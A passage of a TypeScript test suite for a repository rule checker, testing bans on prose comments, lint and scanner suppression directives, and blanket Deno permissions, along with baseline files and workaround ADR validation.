    toolWorkflow("bootstrap", [
      ...nodeToolStep("Install Deno", `\`superman-deno-bootstrap-${NODE_RUN_SUFFIX}\``),
      ...nodeToolStep("Install tools", `\`superman-\${tool}-bootstrap-${NODE_RUN_SUFFIX}\``),
      "      - name: Install denort via step env",
      "        env:",
      `          TOOL_DIR: \${{ runner.temp }}/superman-denort-bootstrap-\${{ github.run_id }}-\${{ github.run_attempt }}`,
      `        run: mkdir -p "\${TOOL_DIR:?TOOL_DIR required}"`,
    ]).trimEnd(),
    "  g6-slow:",
    "    runs-on: ubuntu-24.04",
    "    steps:",
    ...nodeToolStep("Install Archgate", `\`superman-archgate-g6-slow-${NODE_RUN_SUFFIX}\``),
    "",
  ].join("\n");
  repo.write(".github/workflows/ci.yml", workflow);
  const result = repo.check();
  assert.equal(result.status, 0, result.output);
});

test("the Deno declaration and build inputs are effective and protected", (t) => {
  const declaration = fixture(t, "SUP-001", "zero-runtime-deps", "0003-zero-runtime-deps-typescript-only.md");
  declaration.write(".superman/deno-bootstrap/types.d.ts", 'declare module "npm:chalk";\n');
  const declared = declaration.check();
  assert.equal(declared.status, 1, declared.output);
  assert.match(declared.output, /Third-party runtime import/u);

  const build = fixture(t, "SUP-002", "exec-boundary", "0003-zero-runtime-deps-typescript-only.md");
  build.write(
    "deno.json",
    JSON.stringify({ compile: { name: "superman" }, tasks: { build: "deno compile --allow-all src/cli.ts" } }),
  );
  const built = build.check();
  assert.equal(built.status, 1, built.output);
  assert.match(built.output, /blanket permission/u);
});

const DEFAULT_COMMENT_DIRECTIVES = [
  {
    language: "typescript",
    pattern:
      "^///\\s*<reference(?:\\s+(?:path|types|lib|no-default-lib|resolution-mode)\\s*=\\s*(?:\"[^\"\\r\\n]*\"|'[^'\\r\\n]*'))+\\s*/>\\s*$",
    position: "top",
    allowTrailingText: false,
    reason: "Archgate rule file type reference required by pinned Archgate 0.61.0",
  },
];

function commentBaseline(
  overrides: { version?: unknown; decision?: unknown; exclude?: unknown; directives?: unknown; counts?: unknown } = {},
) {
  return `${JSON.stringify(
    {
      version: overrides.version ?? 1,
      ...(overrides.decision !== undefined ? { decision: overrides.decision } : {}),
      exclude: overrides.exclude ?? ["pnpm-lock.yaml", "superman.lock.json"],
      directives: overrides.directives ?? DEFAULT_COMMENT_DIRECTIVES,
      counts: overrides.counts ?? {},
    },
    null,
    2,
  )}\n`;
}

function sup011Fixture(t: TestContext, baselineText: string | null = commentBaseline()) {
  const repo = fixture(t, "SUP-011", "no-prose-comments", "0021-no-prose-comments.md");
  repo.write(".gitignore", ".archgate/rules.d.ts\n");
  repo.write(
    ".archgate/config.json",
    JSON.stringify({ domains: { superman: "SUP", workaround: "WRK" }, strict: true }),
  );
  if (baselineText !== null) repo.write(".superman/comment-baselines.json", baselineText);
  return repo;
}

test("SUP-011 rejects line, block, JSDoc and template-substitution comments across JS and TS extensions", (t) => {
  const cases: readonly [string, string, number, string][] = [
    ["src/line.ts", "export const a = 1;\n// prose comment\n", 2, "export const a = 1;\n"],
    ["src/block.mts", "/* block prose */\nexport const a = 1;\n", 1, "export const a = 1;\n"],
    [
      "src/doc.cts",
      "/**\n * JSDoc prose\n */\nconst a: number = 1;\nmodule.exports = a;\n",
      1,
      "const a: number = 1;\nmodule.exports = a;\n",
    ],
    ["src/tpl.js", `export const s = \`ok \${/* inner */ 1}\`;\n`, 1, `export const s = \`ok \${1}\`;\n`],
    [
      "src/tpl-line.mjs",
      `export const s = \`ok \${(() => {\n  // nested line\n  return 1;\n})()}\`;\n`,
      2,
      `export const s = \`ok \${(() => {\n  return 1;\n})()}\`;\n`,
    ],
    ["src/cjs.cjs", "// commonjs prose\nmodule.exports = 1;\n", 1, "module.exports = 1;\n"],
    ["src/view.tsx", "export const v = <div>{/* jsx comment */}ok</div>;\n", 1, "export const v = <div>ok</div>;\n"],
    ["src/view.jsx", "export const v = <div>ok</div>;\n// after jsx\n", 2, "export const v = <div>ok</div>;\n"],
    ["src/types.d.ts", "// ambient prose\nexport declare const x: number;\n", 1, "export declare const x: number;\n"],
  ];
  for (const [file, invalid, expectedLine, valid] of cases) {
    const bad = sup011Fixture(t);
    bad.write(file, invalid);
    const badResult = bad.check();
    assert.equal(badResult.status, 1, `${file}: ${badResult.output}`);
    assert.ok(badResult.output.includes(file), badResult.output);
    assert.match(badResult.output, new RegExp(`line ${expectedLine}\\b|:${expectedLine}\\b`, "u"));
    assert.match(badResult.output, /GLOSSARY\.md/u);

    const good = sup011Fixture(t);
    good.write(file, valid);
    const goodResult = good.check();
    assert.equal(goodResult.status, 0, `${file}: ${goodResult.output}`);
  }
});

test("SUP-011 ignores comment-like tokens inside strings, templates, regexes, JSX text and hashbangs", (t) => {
  const clean = sup011Fixture(t);
  clean.write(
    "src/inert.ts",
    [
      "#!/usr/bin/env deno // hashbang is not a comment",
      'export const a = "// not a comment /* neither */";',
      "export const b = '/* still not */';",
      "export const c = `raw // not a comment /* neither */`;",
      String.raw`export const d = /\/\/|\/\*.*\*\//gu;`,
      "",
    ].join("\n"),
  );
  clean.write(
    "src/inert.tsx",
    [
      "export const view = <div>don't panic // not a comment /* neither */</div>;",
      'export const attr = <span title="/* inert */">{"// inert"}</span>;',
      "",
    ].join("\n"),
  );
  const cleanResult = clean.check();
  assert.equal(cleanResult.status, 0, cleanResult.output);

  const trailing = sup011Fixture(t);
  trailing.write(
    "src/after-inert.tsx",
    [
      "#!/usr/bin/env deno",
      "export const view = <div>don't panic // inert</div>;",
      "// real comment after JSX",
      "",
    ].join("\n"),
  );
  const trailingResult = trailing.check();
  assert.equal(trailingResult.status, 1, trailingResult.output);
  assert.match(trailingResult.output, /src\/after-inert\.tsx/u);
  assert.match(trailingResult.output, /3/u);
});

test("SUP-011 enforces tool directive position, strict reference grammar, allowTrailingText and suppression ban", (t) => {
  const validTop = sup011Fixture(t);
  validTop.write(
    "src/top.ts",
    [
      "#!/usr/bin/env deno",
      '/// <reference path="../rules.d.ts" />',
      "/// <reference types='node' />",
      '/// <reference lib="es2022" no-default-lib="true" />',
      '/// <reference types="pkg" resolution-mode="import" />',
      "export const x = 1;",
      "",
    ].join("\n"),
  );
  assert.equal(validTop.check().status, 0);

  for (const bogusReference of [
    "/// <reference this whole sentence is arbitrary prose />\nexport const x = 1;\n",
    '/// <reference path="../rules.d.ts" /> arbitrary prose />\nexport const x = 1;\n',
    "/// <reference />\nexport const x = 1;\n",
  ]) {
    const bogus = sup011Fixture(t);
    bogus.write("src/bogus-ref.ts", bogusReference);
    const bogusResult = bogus.check();
    assert.equal(bogusResult.status, 1, `${bogusReference}: ${bogusResult.output}`);
  }

  const middle = sup011Fixture(t);
  middle.write("src/mid.ts", 'export const x = 1;\n/// <reference path="../rules.d.ts" />\n');
  const middleResult = middle.check();
  assert.equal(middleResult.status, 1, middleResult.output);
  assert.match(middleResult.output, /src\/mid\.ts/u);

  const afterProse = sup011Fixture(t);
  afterProse.write(
    "src/after-prose.ts",
    '// first prose\n/// <reference path="../rules.d.ts" />\nexport const x = 1;\n',
  );
  const afterProseResult = afterProse.check();
  assert.equal(afterProseResult.status, 1, afterProseResult.output);
  const afterProseJson = JSON.parse(afterProseResult.stdout);
  assert.equal(afterProseJson.errors, 2, afterProseResult.stdout);

  const emptyDirectives = sup011Fixture(t, commentBaseline({ directives: [] }));
  emptyDirectives.write("src/ref.ts", '/// <reference path="../rules.d.ts" />\nexport const x = 1;\n');
  assert.equal(emptyDirectives.check().status, 1);

  const trailingDenied = sup011Fixture(t);
  trailingDenied.write(
    "src/trailing.ts",
    '/// <reference path="../rules.d.ts" /> trailing prose\nexport const x = 1;\n',
  );
  assert.equal(trailingDenied.check().status, 1);

  const trailingAllowed = sup011Fixture(
    t,
    commentBaseline({
      directives: [
        ...DEFAULT_COMMENT_DIRECTIVES,
        {
          language: "typescript",
          pattern: "^//\\s*SAFETY:",
          position: "any",
          allowTrailingText: true,
          reason: "Fixture safety directive allowing trailing explanation",
        },
        {
          language: "yaml",
          pattern: "^#\\s*NOTE:",
          position: "any",
          allowTrailingText: true,
          reason: "Fixture YAML note directive allowing trailing text",
        },
      ],
    }),
  );
  trailingAllowed.write("src/safe.ts", "export const x = 1;\n// SAFETY: aligned pointer\n");
  trailingAllowed.write("config/note.yml", "name: ok\n# NOTE: schema hint\n");
  assert.equal(trailingAllowed.check().status, 0);

  trailingAllowed.write("config/note.yml", "name: ok\n# NOTE: trivy:ignore:AVD-KSV-0014\n");
  const trivySmuggle = trailingAllowed.check();
  assert.equal(trivySmuggle.status, 1, trivySmuggle.output);
  assert.match(trivySmuggle.output, /config\/note\.yml/u);

  for (const [language, badPattern] of [
    ["typescript", "^//\\s*biome-ignore\\b"],
    ["typescript", "^//\\s*biome-ignore\\s+lint/style/noNonNullAssertion:"],
    ["typescript", "^//\\s*biome_ignore\\b"],
    ["typescript", "^/\\*\\s*biome-ignore-all\\b"],
    ["typescript", "^/\\*\\*\\s*biome-ignore\\b"],
    ["typescript", "^//\\s*@ts-expect-error\\b"],
    ["typescript", "^//\\s*@ts-ignore\\b"],
    ["typescript", "^//\\s*@ts-nocheck\\b"],
    ["typescript", "^/\\*\\s*@ts-nocheck\\b"],
    ["typescript", "^//\\s*eslint-disable\\b"],
    ["typescript", "^//\\s*deno-coverage-ignore\\b"],
    ["typescript", "^//\\s*deno-fmt-ignore\\b"],
    ["typescript", "^//\\s*prettier-ignore\\b"],
    ["typescript", "^//\\s*Stryker disable\\b"],
    ["typescript", "^//\\s*Stryker restore\\b"],
    ["typescript", "^/\\*\\s*c8 ignore\\b"],
    ["typescript", "^/\\*\\s*v8 ignore\\b"],
    ["yaml", "^#\\s*trivy:ignore:"],
    ["typescript", "^//\\s*archgate-ignore\\b"],
    ["elixir", "^#\\s*credo:disable"],
    ["elixir", "^#\\s*sobelow_skip"],
    ["elixir", "^#\\s*coveralls-ignore"],
    ["python", "^#\\s*noqa\\b"],
    ["python", "^#\\s*flake8:\\s*noqa"],
    ["python", "^#\\s*ruff:\\s*noqa"],
    ["python", "^#\\s*type:\\s*ignore"],
    ["python", "^#\\s*pyright:\\s*ignore"],
    ["python", "^#\\s*pylint:\\s*disable"],
    ["python", "^#\\s*pragma:\\s*no cover"],
    ["python", "^#\\s*nosec\\b"],
    ["python", "^#\\s*fmt:\\s*off"],
    ["python", "^#\\s*isort:\\s*skip"],
    ["csharp", "^//\\s*ReSharper disable\\b"],
    ["csharp", "^//\\s*csharpier-ignore\\b"],
    ["csharp", "^//\\s*NOSONAR\\b"],
    ["haskell", "^\\{-\\s*HLINT ignore\\b"],
    ["haskell", "^\\{-\\s*ORMOLU_DISABLE\\b"],
    ["haskell", "^\\{-\\s*FOURMOLU_DISABLE\\b"],
    ["typescript", "^//"],
  ] as const) {
    const repo = sup011Fixture(
      t,
      commentBaseline({
        directives: [
          {
            language,
            pattern: badPattern,
            position: "any",
            allowTrailingText: true,
            reason: "Attempted suppression directive",
          },
        ],
      }),
    );
    repo.write("src/clean.ts", "export const x = 1;\n");
    const result = repo.check();
    assert.equal(result.status, 2, `${badPattern}: ${result.output}`);
    assert.equal(JSON.parse(result.stdout).ruleErrors, 1, `${badPattern}: ${result.output}`);
    assert.match(result.output, /suppression/iu);
  }
});

test("SUP-011 distinguishes YAML and JSON comments from quoted, tagged and block scalars", (t) => {
  const valid = sup011Fixture(t);
  valid.write(
    "config/valid.yml",
    [
      'double: "# not a comment"',
      "single: '# still not'",
      "url: https://example.invalid/#fragment",
      "literal: |",
      "  # inside literal scalar",
      "folded: >-",
      "  # inside folded scalar",
      "script: !!str |",
      "  # inside tagged block scalar",
      "steps:",
      "  - run: |",
      "      # inside sequence mapping block scalar",
      "    env:",
      "      FOO: bar",
      "title: foo - |",
      "other: ok",
      "",
    ].join("\n"),
  );
  valid.write("config/valid.json", JSON.stringify({ url: "https://example.invalid//a/*b*/", escaped: '\\" // ok' }));
  valid.write("config/valid.jsonc", '{"note": "// inside string /* also */"}\n');
  const validResult = valid.check();
  assert.equal(validResult.status, 0, validResult.output);

  for (const [file, content, expectedLine] of [
    ["config/bad.yaml", "name: ci\n# real yaml comment\n", 2],
    ["config/bad-inline.yml", "name: ci # trailing yaml comment\n", 1],
    [
      "config/bad-seq-sibling.yml",
      [
        "steps:",
        "  - run: |",
        "      # inside block scalar",
        "    env:",
        "      FOO: bar",
        "    # sibling prose comment",
        "",
      ].join("\n"),
      6,
    ],
    ["config/bad-mid-dash.yml", "title: foo - |\n  # prose after plain scalar\n", 2],
    ["config/bad-after-tagged.yml", "script: !!str |\n  # inside tagged scalar\n# outside prose\n", 3],
    ["config/bad.jsonc", "// jsonc comment\n{}\n", 1],
    ["config/bad.json", "/* json block comment */\n{}\n", 1],
  ] as const) {
    const bad = sup011Fixture(t);
    bad.write(file, content);
    const badResult = bad.check();
    assert.equal(badResult.status, 1, `${file}: ${badResult.output}`);
    assert.ok(badResult.output.includes(file), badResult.output);
    assert.match(badResult.output, new RegExp(`line ${expectedLine}\\b`, "u"), badResult.output);
  }
});

test("SUP-011 enforces per-file baselines, exclusions, informational shrink/stale entries and baseline rule errors", (t) => {
  const equal = sup011Fixture(
    t,
    commentBaseline({
      decision: "docs/adr/0021-no-prose-comments.md",
      exclude: ["pnpm-lock.yaml", "superman.lock.json", "fixtures/**"],
      counts: { "src/legacy.ts": 2 },
    }),
  );
  equal.write("src/legacy.ts", "// one\n// two\nexport const x = 1;\n");
  equal.write("pnpm-lock.yaml", "# generated lockfile comment\nlockfileVersion: '9.0'\n");
  equal.write("fixtures/ignored.ts", "// excluded fixture comment\nexport const f = 1;\n");
  const equalResult = equal.check();
  assert.equal(equalResult.status, 0, equalResult.output);

  const dirGlobDoesNotExcludeFile = sup011Fixture(t, commentBaseline({ exclude: ["src/same.ts/**"] }));
  dirGlobDoesNotExcludeFile.write("src/same.ts", "// must not be excluded by trailing globstar\nexport const s = 1;\n");
  assert.equal(dirGlobDoesNotExcludeFile.check().status, 1);

  const above = sup011Fixture(t, commentBaseline({ counts: { "src/legacy.ts": 2 } }));
  above.write("src/legacy.ts", "// one\n// two\n// three\nexport const x = 1;\n");
  const aboveResult = above.check();
  assert.equal(aboveResult.status, 1, aboveResult.output);
  assert.match(aboveResult.output, /src\/legacy\.ts is 3, exceeding baseline 2/u);
  assert.match(aboveResult.output, /GLOSSARY\.md/u);

  const belowAndStale = sup011Fixture(t, commentBaseline({ counts: { "src/legacy.ts": 3, "src/deleted.ts": 1 } }));
  belowAndStale.write("src/legacy.ts", "// only one\nexport const x = 1;\n");
  const belowResult = belowAndStale.check();
  assert.equal(belowResult.status, 0, belowResult.output);
  const belowJson = JSON.parse(belowResult.stdout);
  assert.equal(belowJson.pass, true);
  assert.equal(belowJson.warnings, 0);
  assert.equal(belowJson.errors, 0);
  assert.equal(belowJson.infos, 2, belowResult.stdout);
  const infoMessages: string[] = belowJson.results.flatMap((r: { violations: { message: string }[] }) =>
    r.violations.map((v) => v.message),
  );
  assert.ok(
    infoMessages.some((m) => /src\/legacy\.ts fell to 1 \(baseline 3\)/u.test(m)),
    belowResult.stdout,
  );
  assert.ok(
    infoMessages.some((m) => /Baseline entry src\/deleted\.ts \(baseline 1\) no longer exists/u.test(m)),
    belowResult.stdout,
  );

  const missing = sup011Fixture(t, null);
  missing.write("src/clean.ts", "export const x = 1;\n");
  const missingResult = missing.check();
  assert.equal(missingResult.status, 2, missingResult.output);
  assert.equal(JSON.parse(missingResult.stdout).ruleErrors, 1, missingResult.output);
  assert.match(missingResult.output, /comment-baselines\.json/u);

  for (const rawBaseline of [
    "{broken",
    '{"version":2,"exclude":[],"directives":[],"counts":{}}',
    '{"version":1,"decision":"","exclude":[],"directives":[],"counts":{}}',
    '{"version":1,"exclude":[],"directives":[],"counts":{"src/a.ts":1,"src/a.ts":2}}',
    '{"version":1,"exclude":[],"directives":[],"counts":{"src/a.ts":0}}',
    '{"version":1,"exclude":[],"directives":[],"counts":{"src/a.ts":-1}}',
    '{"version":1,"exclude":[],"directives":[],"counts":{"src/a.ts":1.5}}',
    '{"version":1,"exclude":["src/{a,b}.ts"],"directives":[],"counts":{}}',
    '{"version":1,"exclude":["src/[a].ts"],"directives":[],"counts":{}}',
    '{"version":1,"exclude":["!src/a.ts"],"directives":[],"counts":{}}',
    '{"version":1,"exclude":["src/a**b.ts"],"directives":[],"counts":{}}',
    '{"version":1,"exclude":["fixtures/**"],"directives":[],"counts":{"fixtures/a.ts":1}}',
    '{"version":1,"exclude":[],"directives":[{"language":"typescript","pattern":"[unclosed","position":"top","allowTrailingText":false,"reason":"bad"}],"counts":{}}',
  ]) {
    const malformed = sup011Fixture(t, rawBaseline);
    malformed.write("src/a.ts", "export const a = 1;\n");
    const malformedResult = malformed.check();
    assert.equal(malformedResult.status, 2, `${rawBaseline}: ${malformedResult.output}`);
    assert.equal(JSON.parse(malformedResult.stdout).ruleErrors, 1, `${rawBaseline}: ${malformedResult.output}`);
  }
});

test("SUP-011 enforces staged files, Annex B HTML comments and fails closed on unreconcilable source", (t) => {
  const repo = sup011Fixture(t);
  repo.write("src/clean.ts", "export const a = 1;\n");
  repo.git("add", "--all");
  repo.git("commit", "--quiet", "-m", "clean base");

  repo.write("src/staged.ts", "// new prose comment\nexport const b = 2;\n");
  repo.git("add", "src/staged.ts");
  const stagedFail = repo.check(["--staged"]);
  assert.equal(stagedFail.status, 1, stagedFail.output);
  assert.match(stagedFail.output, /src\/staged\.ts/u);

  repo.write("src/staged.ts", "export const b = 2;\n");
  repo.git("add", "src/staged.ts");
  const stagedPass = repo.check(["--staged"]);
  assert.equal(stagedPass.status, 0, stagedPass.output);
  repo.git("commit", "--quiet", "-m", "add clean staged file");

  repo.write(".superman/comment-baselines.json", "{broken");
  repo.git("add", ".superman/comment-baselines.json");
  const stagedBaselineFail = repo.check(["--staged"]);
  assert.equal(stagedBaselineFail.status, 2, stagedBaselineFail.output);
  assert.equal(JSON.parse(stagedBaselineFail.stdout).ruleErrors, 1, stagedBaselineFail.output);
  repo.write(".superman/comment-baselines.json", commentBaseline());
  repo.git("add", ".superman/comment-baselines.json");
  assert.equal(repo.check(["--staged"]).status, 0);

  repo.write(
    ".archgate/adrs/WRK-010-staged.md",
    [
      "---",
      "id: WRK-010",
      "title: Staged dangling workaround",
      "domain: workaround",
      "rules: false",
      'files: ["src/nonexistent.ts"]',
      "---",
      "",
      "Source: docs/adr/0021-no-prose-comments.md",
      "",
    ].join("\n"),
  );
  repo.git("add", ".archgate/adrs/WRK-010-staged.md");
  const stagedWorkaroundFail = repo.check(["--staged"]);
  assert.equal(stagedWorkaroundFail.status, 1, stagedWorkaroundFail.output);
  assert.match(stagedWorkaroundFail.output, /matches no existing file/u);

  const annexBOpen = sup011Fixture(t);
  annexBOpen.write("src/open.cjs", "<!-- html open prose\nconst a = 1;\n");
  const annexBOpenResult = annexBOpen.check();
  assert.equal(annexBOpenResult.status, 1, annexBOpenResult.output);
  assert.match(annexBOpenResult.output, /src\/open\.cjs.*line 1/u);

  const annexBAfter = sup011Fixture(t);
  annexBAfter.write("src/open-after.cjs", "const a = 1; <!-- html open prose\n");
  const annexBAfterResult = annexBAfter.check();
  assert.equal(annexBAfterResult.status, 1, annexBAfterResult.output);
  assert.match(annexBAfterResult.output, /src\/open-after\.cjs.*line 1/u);

  const decrementOk = sup011Fixture(t);
  decrementOk.write("src/decrement.js", "let x = 2;\nexport const y = x-->0;\n");
  assert.equal(decrementOk.check().status, 0);

  const brokenJsonc = sup011Fixture(t);
  brokenJsonc.write("config/broken.jsonc", '{"a": 1 /* unterminated\n');
  const brokenJsoncResult = brokenJsonc.check();
  assert.equal(brokenJsoncResult.status, 2, brokenJsoncResult.output);
  assert.equal(JSON.parse(brokenJsoncResult.stdout).ruleErrors, 1, brokenJsoncResult.output);

  const brokenTs = sup011Fixture(t);
  brokenTs.write("src/broken.ts", "export const = ;\n");
  const brokenTsResult = brokenTs.check();
  assert.equal(brokenTsResult.status, 2, brokenTsResult.output);
  assert.equal(JSON.parse(brokenTsResult.stdout).ruleErrors, 1, brokenTsResult.output);

  const harmlessDual = sup011Fixture(t);
  harmlessDual.write(
    "src/harmless-dual.ts",
    "const r = /foo/g;\nlet x = 6, foo = 2, g = 1;\nexport const q = x/foo/g;\n",
  );
  assert.equal(harmlessDual.check().status, 0);

  for (const dualSource of [
    [
      "const re = /[/* prose */]/g;",
      "let value = 6;",
      "let g = 2;",
      "export const q = value/[/* prose */]/g;",
      "",
    ].join("\n"),
    ['const re = /"[/*]*/;', "let a = 1;", 'export const e = a/"[/*]*/"; // hidden prose "', ""].join("\n"),
  ]) {
    const dual = sup011Fixture(t);
    dual.write("src/div.ts", dualSource);
    const dualResult = dual.check();
    assert.equal(dualResult.status, 2, dualResult.output);
    assert.equal(JSON.parse(dualResult.stdout).ruleErrors, 1, dualResult.output);
    assert.match(dualResult.output, /Cannot reconcile ambiguous regex\/division spelling/u);
  }
});

test("SUP-005 and SUP-011 share scanner fixtures across hidden files, line terminators, YAML quotes and ambiguous JSX", (t) => {
  const sharedAdrs = [
    ["SUP-005", "no-inline-suppression", "0004-no-waivers.md"],
    ["SUP-011", "no-prose-comments", "0021-no-prose-comments.md"],
  ] as const;

  const makeRepo = (adr: "SUP-005" | "SUP-011", slug: string, why: string) => {
    const repo = fixture(t, adr, slug, why);
    repo.write(".gitignore", ".archgate/rules.d.ts\n");
    if (adr === "SUP-011") repo.write(".superman/comment-baselines.json", commentBaseline());
    return repo;
  };

  for (const [adr, slug, why] of sharedAdrs) {
    const hidden = makeRepo(adr, slug, why);
    hidden.write(".superman/ci/hidden.ts", "export const ok = 1;\n");
    hidden.write(".github/workflows/hidden.yml", "name: ok\n");
    hidden.git("add", "--all");
    hidden.git("commit", "--quiet", "-m", "clean hidden base");
    assert.equal(hidden.check().status, 0);

    hidden.write(".superman/ci/hidden.ts", "// biome-ignore lint: fixture reason\ndebugger;\n");
    hidden.git("add", ".superman/ci/hidden.ts");
    const stagedTs = hidden.check(["--staged"]);
    assert.equal(stagedTs.status, 1, `${adr} staged ts: ${stagedTs.output}`);

    hidden.write(".superman/ci/hidden.ts", "export const ok = 1;\n");
    hidden.write(".github/workflows/hidden.yml", "name: ok # trivy:ignore:AVD-KSV-0014\n");
    hidden.git("add", "--all");
    const stagedYml = hidden.check(["--staged"]);
    assert.equal(stagedYml.status, 1, `${adr} staged yml: ${stagedYml.output}`);

    for (const sep of ["\r", "\r\n", "\u2028", "\u2029"]) {
      const term = makeRepo(adr, slug, why);
      term.write("src/term.ts", ["export const a = 1;", "// biome-ignore lint: fixture reason", "debugger;"].join(sep));
      const termResult = term.check();
      assert.equal(termResult.status, 1, `${adr} sep=${JSON.stringify(sep)}: ${termResult.output}`);
      assert.match(termResult.output, /src\/term\.ts.*2/u);
    }

    const yamlRepo = makeRepo(adr, slug, why);
    const inertYaml = ['quoted: &anc "first', "  # trivy:ignore:AVD-KSV-0014", '  last"', ""].join("\n");
    yamlRepo.write("config/anchored.yml", inertYaml);
    assert.equal(yamlRepo.check().status, 0, `${adr} inert anchored yaml`);
    yamlRepo.write("config/anchored.yml", `${inertYaml}kind: "Pod # literal" # trivy:ignore:AVD-KSV-0014\n`);
    const activeYaml = yamlRepo.check();
    assert.equal(activeYaml.status, 1, `${adr} active anchored yaml: ${activeYaml.output}`);

    const jsxRepo = makeRepo(adr, slug, why);
    jsxRepo.write("src/ambiguous.tsx", "export const identity = <T,>(value: T) => value;\n");
    const jsxResult = jsxRepo.check();
    assert.equal(jsxResult.status, 2, `${adr} ambiguous jsx: ${jsxResult.output}`);
    assert.equal(JSON.parse(jsxResult.stdout).ruleErrors, 1, `${adr} ambiguous jsx: ${jsxResult.output}`);
  }
});

test("SUP-011 validates workaround ADRs and rejects dangling scope, wrong source, multi-scope and rules", (t) => {
  const valid = sup011Fixture(t);
  valid.write("src/exec.ts", "export const run = 1;\n");
  valid.write("src/gates/g1.ts", "export const g1 = 1;\n");
  valid.write(
    ".archgate/adrs/WRK-001-exec.md",
    [
      "---",
      "id: WRK-001",
      "title: Workaround for exec file",
      "domain: workaround",
      "rules: false",
      'files: ["src/exec.ts"]',
      "---",
      "",
      "Source: docs/adr/0021-no-prose-comments.md",
      "",
      "## Decision",
      "Pinned tool workaround for src/exec.ts.",
      "",
    ].join("\n"),
  );
  valid.write(
    ".archgate/adrs/WRK-002-gates.md",
    [
      "---",
      "id: WRK-002",
      "title: Workaround for gates folder",
      "domain: workaround",
      "rules: false",
      'files: ["src/gates/**"]',
      "---",
      "",
      "Source: docs/adr/0021-no-prose-comments.md",
      "",
      "## Decision",
      "Pinned tool workaround for src/gates.",
      "",
    ].join("\n"),
  );
  valid.write(
    ".archgate/adrs/WRK-008-shallow.md",
    [
      "---",
      "id: WRK-008",
      "title: Workaround for direct files in gates folder",
      'domain: "workaround"',
      "rules: false",
      'files: ["src/gates/*"]',
      "---",
      "",
      "Source: docs/adr/0021-no-prose-comments.md",
      "",
      "## Decision",
      "Pinned tool workaround for direct files in src/gates.",
      "",
    ].join("\n"),
  );
  const validResult = valid.check();
  assert.equal(validResult.status, 0, validResult.output);

  const invalidCases: readonly [string, string, Record<string, string>, RegExp][] = [
    [
      "dangling-scope",
      [
        "---",
        "id: WRK-003",
        "title: Dangling workaround",
        "domain: workaround",
        "rules: false",
        'files: ["src/missing.ts"]',
        "---",
        "",
        "Source: docs/adr/0021-no-prose-comments.md",
        "",
      ].join("\n"),
      {},
      /matches no existing file/u,
    ],
    [
      "dangling-folder",
      [
        "---",
        "id: WRK-011",
        "title: Dangling folder workaround",
        "domain: workaround",
        "rules: false",
        'files: ["src/missing/**"]',
        "---",
        "",
        "Source: docs/adr/0021-no-prose-comments.md",
        "",
      ].join("\n"),
      {},
      /matches no existing file/u,
    ],
    [
      "wrong-source",
      [
        "---",
        "id: WRK-004",
        "title: Wrong source workaround",
        "domain: workaround",
        "rules: false",
        'files: ["src/exec.ts"]',
        "---",
        "",
        "Source: docs/adr/0004-no-waivers.md",
        "",
      ].join("\n"),
      { "docs/adr/0004-no-waivers.md": "# Other ADR\n" },
      /0021-no-prose-comments\.md/u,
    ],
    [
      "multi-scope",
      [
        "---",
        "id: WRK-005",
        "title: Multi scope workaround",
        "domain: workaround",
        "rules: false",
        'files: ["src/exec.ts", "src/other.ts"]',
        "---",
        "",
        "Source: docs/adr/0021-no-prose-comments.md",
        "",
      ].join("\n"),
      { "src/other.ts": "export const other = 1;\n" },
      /exactly one file or one folder/u,
    ],
    [
      "wildcard-scope",
      [
        "---",
        "id: WRK-006",
        "title: Wildcard scope workaround",
        "domain: workaround",
        "rules: false",
        'files: ["**/*.ts"]',
        "---",
        "",
        "Source: docs/adr/0021-no-prose-comments.md",
        "",
      ].join("\n"),
      {},
      /exactly one file or one folder/u,
    ],
    [
      "missing-files",
      [
        "---",
        "id: WRK-012",
        "title: Missing files workaround",
        "domain: workaround",
        "rules: false",
        "---",
        "",
        "Source: docs/adr/0021-no-prose-comments.md",
        "",
      ].join("\n"),
      {},
      /exactly one file or one folder/u,
    ],
    [
      "empty-files",
      [
        "---",
        "id: WRK-013",
        "title: Empty files workaround",
        "domain: workaround",
        "rules: false",
        "files: []",
        "---",
        "",
        "Source: docs/adr/0021-no-prose-comments.md",
        "",
      ].join("\n"),
      {},
      /exactly one file or one folder/u,
    ],
    [
      "blank-file-entry",
      [
        "---",
        "id: WRK-014",
        "title: Blank entry workaround",
        "domain: workaround",
        "rules: false",
        'files: [""]',
        "---",
        "",
        "Source: docs/adr/0021-no-prose-comments.md",
        "",
      ].join("\n"),
      {},
      /exactly one file or one folder/u,
    ],
    [
      "negation-scope",
      [
        "---",
        "id: WRK-015",
        "title: Negation scope workaround",
        "domain: workaround",
        "rules: false",
        'files: ["!src/exec.ts"]',
        "---",
        "",
        "Source: docs/adr/0021-no-prose-comments.md",
        "",
      ].join("\n"),
      {},
      /exactly one file or one folder/u,
    ],
    [
      "root-globstar-scope",
      [
        "---",
        "id: WRK-016",
        "title: Root globstar workaround",
        "domain: workaround",
        "rules: false",
        'files: ["**"]',
        "---",
        "",
        "Source: docs/adr/0021-no-prose-comments.md",
        "",
      ].join("\n"),
      {},
      /exactly one file or one folder/u,
    ],
    [
      "extglob-scope",
      [
        "---",
        "id: WRK-017",
        "title: Extglob scope workaround",
        "domain: workaround",
        "rules: false",
        'files: ["src/(exec|other).ts"]',
        "---",
        "",
        "Source: docs/adr/0021-no-prose-comments.md",
        "",
      ].join("\n"),
      {},
      /exactly one file or one folder/u,
    ],
    [
      "rules-true-no-companion",
      [
        "---",
        "id: WRK-018",
        "title: Rules true without companion",
        "domain: workaround",
        "rules: true",
        'files: ["src/exec.ts"]',
        "---",
        "",
        "Source: docs/adr/0021-no-prose-comments.md",
        "",
      ].join("\n"),
      {},
      /rules: false/u,
    ],
    [
      "has-rules",
      [
        "---",
        "id: WRK-007",
        "title: Rules true workaround",
        "domain: workaround",
        "rules: true",
        'files: ["src/exec.ts"]',
        "---",
        "",
        "Source: docs/adr/0021-no-prose-comments.md",
        "",
      ].join("\n"),
      {
        ".archgate/adrs/WRK-007-has-rules.rules.ts":
          '/// <reference path="../rules.d.ts" />\nexport default { rules: {} } satisfies RuleSet;\n',
      },
      /rules: false|companion rule file/u,
    ],
    [
      "companion-with-false",
      [
        "---",
        "id: WRK-009",
        "title: Companion file despite rules false",
        "domain: workaround",
        "rules: false",
        'files: ["src/exec.ts"]',
        "---",
        "",
        "Source: docs/adr/0021-no-prose-comments.md",
        "",
      ].join("\n"),
      {
        ".archgate/adrs/WRK-009-companion-with-false.rules.ts":
          '/// <reference path="../rules.d.ts" />\nexport default { rules: {} } satisfies RuleSet;\n',
      },
      /companion rule file/u,
    ],
  ];

